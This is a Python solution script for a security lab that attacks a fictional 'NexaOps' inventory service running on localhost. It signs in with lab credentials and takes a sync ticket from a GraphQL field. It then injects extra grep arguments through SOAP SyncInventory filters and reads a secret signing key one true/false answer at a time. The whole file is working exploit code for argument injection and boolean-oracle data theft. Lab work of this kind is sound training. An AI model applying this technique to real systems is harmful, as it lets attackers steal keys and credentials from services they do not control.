#!/usr/bin/env python3
"""Lab 53 solution: read sync-agent-01's sync signing key through inventory syncs, one true/false answer at a time.

    python3 solve.py [--url http://127.0.0.1:8480]

The chain: the legacy InventorySync SOAP service needs a sync ticket that only the ops console issues (GraphQL
`host(name) { syncTicket }`, visible in introspection). SyncInventory runs `grep -c <filters> inventory/<host>.csv`
with an argument vector and answers only inSync (the exit status). The filter check refuses '..' and a leading
'/', but a filter after the pattern is one more file for grep: `-e ^<prefix>[<set>]...$ conf/sync-signing.key`
asks whether the key matches. 12 characters x 4 questions read the key, and ConfirmSync proves it.
Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
HOST = "db-01"
HEX = "0123456789abcdef"
LENGTH = 12


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def send(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()


def fault(text):
    message = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
    detail = re.search(r"<detail><message>(.*?)</message></detail>", text, re.S)
    return " ".join(m.group(1) for m in (message, detail) if m)


class InventorySync:
    def __init__(self, base, key):
        status, wsdl = send("GET", f"{base}/soap/InventorySync?wsdl")
        namespace = re.search(r'targetNamespace="([^"]+)"', wsdl) if status == 200 else None
        if not namespace or "SyncInventory" not in wsdl:
            fail("no InventorySync WSDL")
        self.base, self.key, self.ns, self.ticket = base, key, namespace.group(1), ""

    def call(self, operation, inner):
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:i="{self.ns}"><s:Header>'
                    f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>marcus.chen'
                    f"</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password></wsse:UsernameToken>"
                    f"</wsse:Security></s:Header><s:Body><i:{operation}>{inner}</i:{operation}></s:Body></s:Envelope>")
        return send("POST", f"{self.base}/soap/InventorySync", envelope.encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{self.ns}/{operation}"'})

    def sync(self, filters):
        items = "".join(f"<item>{escape(value)}</item>" for value in filters)
        ticket = f"<ticket>{self.ticket}</ticket>" if self.ticket else ""
        status, text = self.call("SyncInventory", f"{ticket}<filters>{items}</filters>")
        if status != 200:
            fail(f"SyncInventory refused the filters ({status}): {fault(text)}")
        return "<inSync>true</inSync>" in text

    def ask(self, found, chars, key_file):
        """Does the key file hold <found>, then one of <chars>, then the rest of the 12 characters?"""
        pattern = "^" + found + "[" + chars + "]" + "[0-9a-f]" * (LENGTH - len(found) - 1) + "$"
        return self.sync(["-e", pattern, key_file])

    def confirm(self, signature):
        return self.call("ConfirmSync", f"<ticket>{self.ticket}</ticket><signature>{signature}</signature>")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")
    service = InventorySync(base, key)

    # 1. The way in: a sync without a ticket says the ops console issues them.
    status, text = service.call("SyncInventory", "<filters><item>postgresql</item></filters>")
    if status != 500 or "ops console" not in text:
        fail(f"expected a fault about sync tickets ({status})")
    print(f"[+] SyncInventory without a ticket: {fault(text)}")

    # 2. The ops console (GraphQL) has the ticket on a Host field the pages never ask for.
    status, text = send("POST", f"{base}/graphql",
                        json.dumps({"query": "query($h: String!) { host(name: $h) { hostname syncTicket "
                                             "{ ticket expiresAt } } }", "variables": {"h": HOST}}).encode(),
                        {"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    ticket = ((json.loads(text).get("data") or {}).get("host") or {}).get("syncTicket") if status == 200 else None
    if not ticket:
        fail(f"no sync ticket for {HOST} ({status}): {text[:300]}")
    service.ticket = ticket["ticket"]
    print(f"[+] GraphQL host({HOST}).syncTicket -> {service.ticket} (until {ticket['expiresAt']})")

    # 3. A normal sync answers only true or false; a wrong signature names the key file.
    if not service.sync(["postgresql"]) or service.sync(["redis-server"]):
        fail("a normal inventory sync did not answer as expected")
    status, text = service.confirm("000000000000")
    key_file = re.search(r"(conf/[A-Za-z0-9._-]+\.key)", text)
    if status != 500 or not key_file:
        fail(f"expected ConfirmSync to name the key file ({status})")
    key_file = key_file.group(1)
    print(f"[+] inSync answers true/false; ConfirmSync: {fault(text)}")

    # 4. A filter after the pattern is one more file for grep: is the answer the key file's?
    if not service.ask("", HEX, key_file) or service.ask("", "xyz", key_file):
        fail("the filters do not decide the answer (always-true / always-false questions)")
    print(f"[+] the filters decide the answer: -e <pattern> {key_file}")

    # 5. Read the 12 hexadecimal characters, halving the candidates each time.
    secret = ""
    for position in range(1, LENGTH + 1):
        candidates = HEX
        while len(candidates) > 1:
            half = candidates[: len(candidates) // 2]
            candidates = half if service.ask(secret, half, key_file) else candidates[len(half):]
        secret += candidates
        print(f"    sync-signing.key[{position:2d}] = {candidates}   ({secret})")

    # 6. Prove it with ConfirmSync.
    status, text = service.confirm(secret)
    if status != 200 or "<confirmed>true</confirmed>" not in text:
        fail(f"ConfirmSync did not accept {secret} ({status}): {fault(text)}")
    print(f"[+] sync signing key of sync-agent-01: {secret} (accepted by ConfirmSync)")


if __name__ == "__main__":
    main()
